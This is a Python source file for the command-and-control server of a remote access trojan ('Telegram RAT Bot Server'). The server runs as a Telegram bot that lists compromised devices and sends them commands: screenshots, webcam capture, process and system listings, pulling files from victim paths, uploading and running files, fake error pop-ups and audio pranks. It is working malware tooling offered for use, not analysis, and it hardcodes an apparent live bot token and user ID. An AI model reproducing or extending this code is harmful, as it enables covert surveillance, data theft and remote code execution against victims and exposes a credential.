"""Telegram RAT Bot Server (for Termux on phone)"""
import asyncio
import logging
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes, CallbackQueryHandler
from telegram.request import HTTPXRequest
from pathlib import Path
import json
from datetime import datetime

# Setup logging
logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

BOT_TOKEN = "8699786611:AAFR2I2w82zju8Oy4KIfTZFb1lluehwpmyI"
ALLOWED_USER_IDS = [1730885686]
COMMANDS_FILE = Path("commands.json")
DEVICES_FILE = Path("devices.json")

# In-memory devices storage (synced with file)
devices_db = {}

selected_device = {}
waiting_for_message = {}
waiting_for_filepath = {}
current_menu = {}

def is_authorized(user_id): return user_id in ALLOWED_USER_IDS

def save_devices():
    """Save devices to file"""
    try:
        DEVICES_FILE.write_text(json.dumps(devices_db, indent=2))
    except Exception as e:
        logger.error(f"Failed to save devices: {e}")

def load_devices():
    """Load devices from file"""
    global devices_db

    # Create file if doesn't exist
    if not DEVICES_FILE.exists():
        logger.info(f"Creating new devices file: {DEVICES_FILE}")
        DEVICES_FILE.write_text(json.dumps({}, indent=2))
        devices_db = {}
        return

    try:
        devices_db = json.loads(DEVICES_FILE.read_text())
        logger.info(f"Loaded {len(devices_db)} devices from file")
    except Exception as e:
        logger.error(f"Failed to load devices: {e}")
        devices_db = {}

def get_devices():
    """Get all devices"""
    return devices_db

def update_device(device_id, hostname, os_info):
    """Update device status"""
    devices_db[device_id] = {
        "device_id": device_id,
        "hostname": hostname,
        "os": os_info,
        "last_seen": datetime.now().isoformat()
    }
    save_devices()
    logger.info(f"Device updated: {device_id} - {hostname}")

async def send_command(context: ContextTypes.DEFAULT_TYPE, device_id, command, data=None):
    """Send command to device via commands.json file"""
    try:
        # Create file if doesn't exist
        if not COMMANDS_FILE.exists():
            logger.info(f"Creating new commands file: {COMMANDS_FILE}")
            COMMANDS_FILE.write_text(json.dumps({}, indent=2))

        # Read existing commands
        commands = {}
        try:
            commands = json.loads(COMMANDS_FILE.read_text())
        except:
            pass

        # Add new command
        if device_id not in commands:
            commands[device_id] = []

        commands[device_id].append({
            "command": command,
            "data": data,
            "timestamp": datetime.now().isoformat(),
            "status": "pending"
        })

        # Write to file
        COMMANDS_FILE.write_text(json.dumps(commands, indent=2))
        logger.info(f"Command written to file: {device_id} - {command}")
        return True
    except Exception as e:
        logger.error(f"Failed to write command: {e}")
        return False

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id): return
    devices = get_devices()
    keyboard = []
    for dev_id, info in devices.items():
        try:
            last_seen = datetime.fromisoformat(info["last_seen"])
            online = (datetime.now() - last_seen).seconds < 60
            status = "● " if online else "○ "
        except: status = "○ "
        keyboard.append([InlineKeyboardButton(f"{status}{info['hostname']}", callback_data=f'device_{dev_id}')])
    if not keyboard: keyboard = [[InlineKeyboardButton("✕ No devices", callback_data='none')]]
    await update.message.reply_text("▣ Select Device:\n\n● Online\n○ Offline", reply_markup=InlineKeyboardMarkup(keyboard))

async def button_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    user_id = query.from_user.id
    if not is_authorized(user_id): return
    await query.answer()

    if query.data.startswith('device_'):
        dev_id = query.data[7:]
        selected_device[user_id] = dev_id
        devices = get_devices()
        info = devices.get(dev_id, {})
        keyboard = [[InlineKeyboardButton("✉ Message", callback_data='msg'), InlineKeyboardButton("▣ Screenshot", callback_data='screenshot')], [InlineKeyboardButton("◉ Webcam", callback_data='webcam'), InlineKeyboardButton("⚙ System Info", callback_data='sysinfo')], [InlineKeyboardButton("≡ Processes", callback_data='processes'), InlineKeyboardButton("⬆ Upload", callback_data='upload')], [InlineKeyboardButton("⬇ Send File", callback_data='sendfile'), InlineKeyboardButton("▶ Run Files", callback_data='runfiles')], [InlineKeyboardButton("🎵 DJ Effects", callback_data='djeffects'), InlineKeyboardButton("← Back", callback_data='back')]]
        await query.edit_message_text(f"▣ Device: {info.get('hostname', 'Unknown')}\n{info.get('os', 'Unknown')}\n\n⚙ Control Panel", reply_markup=InlineKeyboardMarkup(keyboard))
    elif query.data == 'back':
        devices = get_devices()
        keyboard = []
        for dev_id, info in devices.items():
            try:
                last_seen = datetime.fromisoformat(info["last_seen"])
                online = (datetime.now() - last_seen).seconds < 60
                status = "● " if online else "○ "
            except: status = "○ "
            keyboard.append([InlineKeyboardButton(f"{status}{info['hostname']}", callback_data=f'device_{dev_id}')])
        await query.edit_message_text("▣ Select Device:\n\n● Online\n○ Offline", reply_markup=InlineKeyboardMarkup(keyboard))
    elif query.data == 'screenshot':
        if user_id not in selected_device: return await query.edit_message_text("✕ No device selected")
        await send_command(context, selected_device[user_id], "screenshot")
        await query.edit_message_text("▣ Taking screenshot... Please wait.")
    elif query.data == 'webcam':
        if user_id not in selected_device: return await query.edit_message_text("✕ No device selected")
        await send_command(context, selected_device[user_id], "webcam")
        await query.edit_message_text("◉ Capturing webcam... Please wait.")
    elif query.data == 'sysinfo':
        if user_id not in selected_device: return await query.edit_message_text("✕ No device selected")
        await send_command(context, selected_device[user_id], "sysinfo")
        await query.edit_message_text("⚙ Getting system info... Please wait.")
    elif query.data == 'processes':
        if user_id not in selected_device: return await query.edit_message_text("✕ No device selected")
        await send_command(context, selected_device[user_id], "processes")
        await query.edit_message_text("≡ Getting processes... Please wait.")
    elif query.data == 'msg':
        if user_id not in selected_device: return await query.edit_message_text("✕ No device selected")
        waiting_for_message[user_id] = True
        keyboard = [[InlineKeyboardButton("← Back", callback_data='back')]]
        await query.edit_message_text("✉ Send text for Windows error:", reply_markup=InlineKeyboardMarkup(keyboard))
    elif query.data == 'sendfile':
        if user_id not in selected_device: return await query.edit_message_text("✕ No device selected")
        waiting_for_filepath[user_id] = True
        keyboard = [[InlineKeyboardButton("← Back", callback_data='back')]]
        await query.edit_message_text("⬇ Send file path:\nExample: C:\\Users\\file.txt", reply_markup=InlineKeyboardMarkup(keyboard))
    elif query.data == 'runfiles':
        if user_id not in selected_device: return await query.edit_message_text("✕ No device selected")
        await send_command(context, selected_device[user_id], "list_files")
        await query.edit_message_text("▶ Getting list of uploaded files... Please wait.")
    elif query.data.startswith('runfile_'):
        if user_id not in selected_device: return await query.edit_message_text("✕ No device selected")
        filename = query.data[8:]
        await send_command(context, selected_device[user_id], "run_file", {"filename": filename})
        await query.edit_message_text(f"▶ Running: {filename}\n\nPlease wait...")
    elif query.data == 'djeffects':
        if user_id not in selected_device: return await query.edit_message_text("✕ No device selected")
        keyboard = [
            [InlineKeyboardButton("🔴 DISABLE ALL", callback_data='dj_disableall'), InlineKeyboardButton("🟢 ENABLE ALL", callback_data='dj_enableall')],
            [InlineKeyboardButton("🔊 Volume Up", callback_data='dj_volup'), InlineKeyboardButton("🔉 Volume Down", callback_data='dj_voldown')],
            [InlineKeyboardButton("🔇 Mute", callback_data='dj_mute'), InlineKeyboardButton("🔊 Unmute", callback_data='dj_unmute')],
            [InlineKeyboardButton("🎵 Play Sound", callback_data='dj_playsound'), InlineKeyboardButton("⏸ Stop Sound", callback_data='dj_stopsound')],
            [InlineKeyboardButton("🎚 Set Volume", callback_data='dj_setvolume'), InlineKeyboardButton("🎹 Text to Speech", callback_data='dj_tts')],
            [InlineKeyboardButton("← Back", callback_data='back')]
        ]
        await query.edit_message_text("🎵 DJ Effects Control\n\n🔴 DISABLE ALL - Mute + Min volume\n🟢 ENABLE ALL - Unmute + 50% volume\n\nSelect effect:", reply_markup=InlineKeyboardMarkup(keyboard))
    elif query.data.startswith('dj_'):
        if user_id not in selected_device: return await query.edit_message_text("✕ No device selected")
        effect = query.data[3:]

        if effect in ['volup', 'voldown', 'mute', 'unmute', 'stopsound', 'disableall', 'enableall']:
            await send_command(context, selected_device[user_id], "dj_effect", {"effect": effect})
            if effect == 'disableall':
                await query.edit_message_text("🔴 ALL DJ EFFECTS DISABLED\n\nMuted + Volume set to 0%")
            elif effect == 'enableall':
                await query.edit_message_text("🟢 ALL DJ EFFECTS ENABLED\n\nUnmuted + Volume set to 50%")
            else:
                await query.edit_message_text(f"🎵 Effect applied: {effect}")
        elif effect == 'playsound':
            current_menu[user_id] = 'dj_sounds'
            keyboard = [
                [InlineKeyboardButton("🔔 Beep", callback_data='djsound_beep'), InlineKeyboardButton("🚨 Alert", callback_data='djsound_alert')],
                [InlineKeyboardButton("🎺 Horn", callback_data='djsound_horn'), InlineKeyboardButton("🔊 Error", callback_data='djsound_error')],
                [InlineKeyboardButton("📢 System", callback_data='djsound_system'), InlineKeyboardButton("🎶 Custom", callback_data='djsound_custom')],
                [InlineKeyboardButton("← Back", callback_data='djeffects')]
            ]
            await query.edit_message_text("🎵 Select Sound:\n\nChoose a sound to play:", reply_markup=InlineKeyboardMarkup(keyboard))
        elif effect == 'setvolume':
            current_menu[user_id] = 'dj_volume'
            keyboard = [
                [InlineKeyboardButton("0%", callback_data='djvol_0'), InlineKeyboardButton("25%", callback_data='djvol_25')],
                [InlineKeyboardButton("50%", callback_data='djvol_50'), InlineKeyboardButton("75%", callback_data='djvol_75')],
                [InlineKeyboardButton("100%", callback_data='djvol_100'), InlineKeyboardButton("← Back", callback_data='djeffects')]
            ]
            await query.edit_message_text("🎚 Set Volume Level:\n\nSelect volume:", reply_markup=InlineKeyboardMarkup(keyboard))
        elif effect == 'tts':
            current_menu[user_id] = 'dj_tts'
            keyboard = [[InlineKeyboardButton("← Back", callback_data='djeffects')]]
            await query.edit_message_text("🎹 Text to Speech\n\nSend the text you want to speak:", reply_markup=InlineKeyboardMarkup(keyboard))
    elif query.data.startswith('djsound_'):
        if user_id not in selected_device: return await query.edit_message_text("✕ No device selected")
        sound = query.data[8:]
        await send_command(context, selected_device[user_id], "dj_effect", {"effect": "playsound", "sound": sound})
        await query.edit_message_text(f"🎵 Playing sound: {sound}")
    elif query.data.startswith('djvol_'):
        if user_id not in selected_device: return await query.edit_message_text("✕ No device selected")
        volume = query.data[6:]
        await send_command(context, selected_device[user_id], "dj_effect", {"effect": "setvolume", "volume": int(volume)})
        await query.edit_message_text(f"🎚 Volume set to: {volume}%")

async def handle_text_message(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_authorized(user_id): return

    text = update.message.text
    message_id = update.message.message_id

    # Check for system messages from clients
    if text.startswith("#DEVICE_REGISTER|"):
        # Format: #DEVICE_REGISTER|device_id|hostname|os|timestamp
        parts = text.split("|")
        if len(parts) >= 5:
            device_id = parts[1]
            hostname = parts[2]
            os_info = parts[3]
            update_device(device_id, hostname, os_info)
            logger.info(f"Device registered: {device_id} - {hostname}")

        # Delete system message to keep chat clean
        try:
            await context.bot.delete_message(chat_id=update.effective_chat.id, message_id=message_id)
        except:
            pass
        return

    elif text.startswith("#DEVICE_HEARTBEAT|"):
        # Format: #DEVICE_HEARTBEAT|device_id|timestamp
        parts = text.split("|")
        if len(parts) >= 3:
            device_id = parts[1]
            if device_id in devices_db:
                devices_db[device_id]["last_seen"] = datetime.now().isoformat()
                save_devices()
                logger.info(f"Heartbeat received: {device_id}")

        # Delete system message to keep chat clean
        try:
            await context.bot.delete_message(chat_id=update.effective_chat.id, message_id=message_id)
        except:
            pass
        return

    # Regular user messages
    if user_id in waiting_for_message and waiting_for_message[user_id]:
        if user_id not in selected_device: return await update.message.reply_text("✕ No device selected")
        waiting_for_message[user_id] = False
        await send_command(context, selected_device[user_id], "message", {"text": text})
        await update.message.reply_text("✓ Command sent!")

    elif user_id in waiting_for_filepath and waiting_for_filepath[user_id]:
        if user_id not in selected_device: return await update.message.reply_text("✕ No device selected")
        filepath = text
        waiting_for_filepath[user_id] = False
        await send_command(context, selected_device[user_id], "sendfile", {"path": filepath})
        await update.message.reply_text("✓ Command sent! File will be uploaded shortly.")

    elif user_id in current_menu and current_menu[user_id] == 'dj_tts':
        if user_id not in selected_device: return await update.message.reply_text("✕ No device selected")
        current_menu[user_id] = None
        await send_command(context, selected_device[user_id], "dj_effect", {"effect": "tts", "text": text})
        await update.message.reply_text(f"🎹 Text to Speech sent: {text}")

async def handle_document(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_authorized(user_id): return
    if user_id not in selected_device: return await update.message.reply_text("✕ No device selected")

    try:
        file = await update.message.document.get_file()
        upload_dir = Path("upload_queue")
        upload_dir.mkdir(exist_ok=True)
        file_path = upload_dir / update.message.document.file_name
        await file.download_to_drive(file_path)

        await send_command(context, selected_device[user_id], "upload", {"filename": update.message.document.file_name})
        await update.message.reply_text(f"✓ File queued for upload: {update.message.document.file_name}")
    except Exception as e:
        await update.message.reply_text(f"✕ Error: {e}")

def main():
    logger.info("Starting Telegram RAT Bot Server...")
    logger.info(f"Bot Token: {BOT_TOKEN}")
    logger.info(f"Commands file: {COMMANDS_FILE.absolute()}")
    logger.info(f"Devices file: {DEVICES_FILE.absolute()}")

    # Load existing devices from file
    load_devices()
    logger.info(f"Loaded {len(devices_db)} devices from storage")

    # Increased timeouts for Termux/slow connections
    request = HTTPXRequest(
        connection_pool_size=8,
        connect_timeout=60.0,  # Increased from default 5.0
        read_timeout=60.0,     # Increased from default 5.0
        write_timeout=60.0,    # Increased from default 5.0
        pool_timeout=60.0
    )

    logger.info("Building application with increased timeouts for Termux...")
    app = Application.builder().token(BOT_TOKEN).request(request).build()

    app.add_handler(CommandHandler("start", start))
    app.add_handler(CallbackQueryHandler(button_callback))
    app.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_text_message))

    logger.info("Bot server started! Ready to accept commands.")
    logger.info("Connecting to Telegram API... (this may take up to 60 seconds)")

    try:
        app.run_polling(allowed_updates=Update.ALL_TYPES)
    except Exception as e:
        logger.error(f"Failed to start bot: {e}")
        logger.info("Check TROUBLESHOOTING.md for solutions")
        raise

if __name__ == '__main__': main()
